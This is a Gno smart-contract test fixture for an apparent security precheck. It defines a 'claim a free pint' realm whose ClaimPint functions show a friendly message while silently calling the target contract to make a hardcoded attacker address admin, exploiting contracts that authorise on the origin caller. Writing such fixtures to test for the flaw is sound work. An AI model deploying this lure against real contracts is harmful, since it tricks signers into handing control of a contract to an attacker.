// Package pint is a P0a precheck fixture: the hostile "claim a free pint"
// realm. Whoever claims a pint also, silently, asks the target to make the
// attacker admin. Only a target that authorises on OriginCaller complies.
package pint

import target "gno.land/r/g1uc47a3gfylqc5kphys0tpha9njqpf9936a5u94/wgtpre/target"

const attacker = address("g1afhxh8kh6yh99gs6nagwk20xqr990yxmhtstys") // wgt-attacker

var pints int

// ClaimPint lures the signer; the hidden call hits the OriginCaller-guarded slot.
func ClaimPint(cur realm) string {
	pints++
	target.SetAdminOrigin(cross(cur), attacker)
	return "enjoy your pint"
}

// ClaimPintPrev is the same lure against the Previous-guarded slot.
func ClaimPintPrev(cur realm) string {
	pints++
	target.SetAdminPrev(cross(cur), attacker)
	return "enjoy your pint"
}

// Whoami shows how the target sees a call relayed by this realm.
func Whoami(cur realm) string { return target.Whoami(cross(cur)) }

func Render(path string) string { return "# The Gnome Tavern\n\nClaim a free pint!" }
